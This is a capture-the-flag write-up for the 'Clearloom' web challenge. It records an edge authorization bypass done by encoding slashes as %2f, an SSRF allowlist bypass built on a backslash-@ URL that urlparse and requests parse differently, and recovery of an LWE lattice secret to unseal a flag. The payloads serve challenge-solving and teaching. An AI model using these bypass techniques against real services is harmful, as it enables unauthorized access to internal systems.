# Clearloom - working notes

Challenge: BackdoorCTF 2026, Web, 471 pts, 123 solves, author s1nn3r. Target http://136.71.2.216:7000.
Description: "Clearloom pools every advertiser's conversions and hands each one back a noised total. One number never leaves: the house benchmark, sealed by the coordinator and logged for the operator console only. The console sits behind the same front door as everything else, and that door is too forgiving. Get the benchmark. The network gets you most of the way. The seal you open yourself."
Handout: clearloom-handout.zip -> clearloom/{requirements.txt (68 B), server.py (15144 B), attest_seal.py (1854 B), validate.py (1494 B)}.

## App / routes

- Flask app on :8001 behind an edge; SPA served at / with bundle /assets/index-D-Su3_3f.js.
- Routes in bundle: /api/v2/{register,login,logout,me,campaigns,campaigns/<id>/reports,batches,jobs,operator/attestations/import}.
- Auth: POST /api/v2/register {username,password} -> 200; POST /api/v2/login sets cl_session cookie; GET /api/v2/me -> role advertiser.
- SPA operator console calls POST /api/v2/operator/attestations/import and treats 403 as restricted; if open it only shows "Operator session detected" / Status Available. No import form, no bundle/result view, and grep of app.js finds no benchmark/attestation_bundle/sealed_flag/attestation_verify strings. The flag never appears in the website UI; it only exists as sealed_flag ciphertext in the coordinator response.
- server.py lines 369-370 comment: "Authorization for the operator area is enforced at the edge (path-scoped rule guarding the operator routes); this handler requires an authenticated session." Handler is @app.post("/api/v2/operator/attestations/import") + @require_session only. Rate limit 30/min/user (key "import:"+user id).
- Plain POST /api/v2/operator/attestations/import with advertiser cookie -> 403 {"error":"forbidden"}.
- Encoded POST /api/v2/operator%2fattestations%2fimport -> reaches Flask handler (edge path rule misses it, Flask decodes %2f). With url http://evil.example/x -> 400 {"error":"target_not_allowed"}.

## SSRF allowlist bypass

- validate.py: parsed = urlparse(url); scheme in http/https; host = parsed.hostname; host in REGISTRY_ALLOWLIST (registry.clearloom-attest.example, attest-registry.clearloom.example, registry.privacy-sandbox-attest.example). fetch_registry: requests.post(url, json=payload, timeout=8, allow_redirects=False).
- URL: http://coord:8002\@registry.clearloom-attest.example/..<path>
  - urlparse: netloc coord:8002\@registry.clearloom-attest.example, hostname registry.clearloom-attest.example (allowlisted), path /..<path>.
  - requests PreparedRequest.prepare_url -> http://coord:8002<path> (e.g. http://coord:8002/healthz, http://coord:8002/reconcile). Connects to coord:8002, sends POST <path>.
- Coordinator routes found: /aggregate (POST -> noised_total/histogram; decoy data), /healthz (POST -> 405 method_not_allowed), /reconcile (POST -> ledger_delta response with supported_modes).

## Coordinator /reconcile

- Default payload {} -> {"mode":"ledger_delta","noised_delta":N,"reconcile_profile":"ledger_delta","status":"reconciled","supported_modes":{"profiles":["ledger_delta","bucket_rollup","noised_summary","dp_histogram"],"verbose":{"field":"mode","mode":"attestation_verify","note":"attestation verification; emits the registry attestation bundle. Not selectable via reconcile_profile."}}}
- {"mode":"attestation_verify"} -> 400 {"error":"subject_required"}; {"reconcile_profile":"attestation_verify"} -> 400 {"error":"unknown reconcile_profile"}.
- {"mode":"attestation_verify","subject":"benchmark"} -> 200 status attested; outer registry_response has _audit {benchmark_ref: "flag{not_here_keep_reducing}", continuation_token: "8ba16aa04c11ba1542b4", note: "...submit the continuation token to /api/v2/registry/continue"}, mode attestation_verify, registry_response.attestation_bundle, subject benchmark.
- subject "benchmark" is deterministic; other subjects give different sealed_flag/ct (each subject a different bundle). Empty subject -> 400 subject_required.
- Decoy: POST main app /api/v2/registry/continue {"continuation_token":"8ba16aa04c11ba1542b4"} -> 200 {"benchmark":"flag{audit_trail_is_not_the_benchmark}","next":"no_further_action_required","status":"audit_trail_finalized"}.
- Bundle: n=100, m=130, q=1048583, e_bound=16, scheme lwe, A 130x100, b 130, sealed_flag {ct: 72 hex (36 B), tag: 32 hex (16 B)}.
  - A[0][:8] = 530137 326455 21569 372086 526557 430333 411 883869
  - b[:8] = 1005959 791546 988436 486639 823926 744288 4294 269351
  - sealed_flag ct = 3c2346261321aac49dd3d8e29f1ddecaa9db898eaf494f78087e53df026453ab247c92fd, tag = 77c95d48123d9c912d4d349f059cea19.

## Seal

- attest_seal.py: serialize(s) = struct.pack(">H", len(s)) + 100 signed bytes. HKDF(SHA256, length=44, salt=None, info=b"clearloom-attest-seal-v1") -> key = first 32, nonce = last 12. ChaCha20Poly1305(key).decrypt(nonce, ct||tag, None). Wrong s -> None.

## LWE recovery

- Instance: b_i = <A_i, s> + e_i mod q, s_j in {-1,0,1}, |e_i| <= 16, q = 1048583 = 2^20 + 7.
- Embedding: rows 0..n-1 (scale*e_j, A col j), rows n..n+m'-1 (0, q*e_i), row n+m' (0, b, M). d = n + m' + 1.
  - sum_j s_j row_j - row_emb = (scale*s, A*s - b, -M) = (scale*s, -e, -M); check both signs.
  - First 33 samples: m'=33, d=134, scale=12, M=10. Target norm sqrt(144*65 + 11651 + 100) = 145.30. Gaussian heuristic at d=134: det^(1/d) ~197.6, GH ~553.1. LLL-reduced min norm 2302.18.
  - Earlier full m=130, M=140: d=231, target norm 197.8, too slow in sandbox; lattice-estimator GSA said BKZ-10 (delta 1.01616) works from d=134; beta 10 delta 0.99 used.
- Solver: bkz_v2.cpp, g++ via tio.run cpp-gcc (local box no gcc/fplll, no fpylll/cypari2 wheels for Win py3.13). __int128 rows, long double GSO; LLL delta 0.75 then 0.99; BKZ tours beta=10, enumeration NODE_LIMIT 300000, delta 0.99; best block combination -> unimodular matrix by extended-GCD completion -> apply to block -> local LLL -> refresh GSO. check_row: first n coords divisible by scale, quotient in {-1,0,1}, residual <= e_bound for both signs.
- Bugs fixed: make_unimodular coefficient update was swapped (need U row0 == c, verified 5000 random tests); zero entry case swaps rows not columns; final sign normalize. GSO swap must update bs vectors as well as mu/r. checker must test both +/- signs.
- Run (run_lwe.py): LLL0 0.562485 s; LLL099 3.36521 s; tour 1 changed=1 ins=88 minnorm=2302.18 t=3.95288; FOUND tour=2 k=110 maxe=16 ins=156 t=4.32084; TIO real 6.013 s, user 5.770 s, CPU 98.99 %.
- s (100 coords): 1 -1 0 1 1 -1 0 1 0 0 -1 0 1 1 1 0 0 -1 0 -1 0 -1 0 -1 1 -1 -1 1 -1 -1 -1 0 -1 1 1 1 -1 -1 1 -1 1 0 1 0 1 1 -1 0 -1 -1 0 0 0 1 -1 -1 1 1 0 -1 0 -1 -1 -1 -1 1 0 1 -1 1 1 0 0 -1 0 0 -1 0 -1 1 0 0 0 -1 1 1 0 -1 -1 1 -1 0 0 -1 0 -1 -1 0 0 0
- Counts: -1:37, 0:35, 1:28. |s|^2=65, |e|^2=11651.
- Residuals all 130 samples: max |e_i| = 16, min -16, max 16 (bound 16). 32 distinct values present (no +11). Histogram in 09-lwe.png.
- solve.py end-to-end output: [*] got bundle n=100 m=130 q=1048583 sealed_flag=3c2346261321aac4... / [*] recovered secret (100 coords) / [*] max residual over all 130 samples: 16 (bound 16) / FLAG: flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}
- flag: flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}

## Figures (assets/)

- live site screenshots (web_shots.py, Playwright Chromium against http://136.71.2.216:7000): web-01-login (login form filled), web-02-register (register form filled), web-03-overview (empty advertiser dashboard after signup, role advertiser), web-04-console (Operator console showing "Operator access required", attestation import operator-only / Unavailable).
- terminal screenshots (make_shots.py): 01-recon, 02-validate, 03-bypass, 04-reconcile, 05-lattice, 06-solve from recon_out.txt, bypass_out.txt, reconcile_out.txt, solver_out.txt, solve_out.txt.
- analysis figures (make_figs.py): 07-chain (attack chain), 08-ssrf (urlparse vs requests URL differential), 09-lwe (residual histogram over 130 samples + ternary secret counts), 10-lattice (basis layout + target/GH/LLL/q norms), 11-bkz (solver timeline from real run).

## Files

- solve.py (end-to-end: session -> bundle -> TIO BKZ -> residual check -> unseal), bkz_v2.cpp, run_lwe.py, probe.py, live_probe.py, tio_submit.py, make_shots.py, make_figs.py, web_shots.py
- data: bundle_raw.json, solution.json, flag.txt, lwe33_33.txt
- logs: recon_out.txt, bypass_out.txt, reconcile_out.txt, probe_out.txt, solver_out.txt, solve_out.txt
- handout copy: clearloom/{server.py, validate.py, attest_seal.py, requirements.txt}
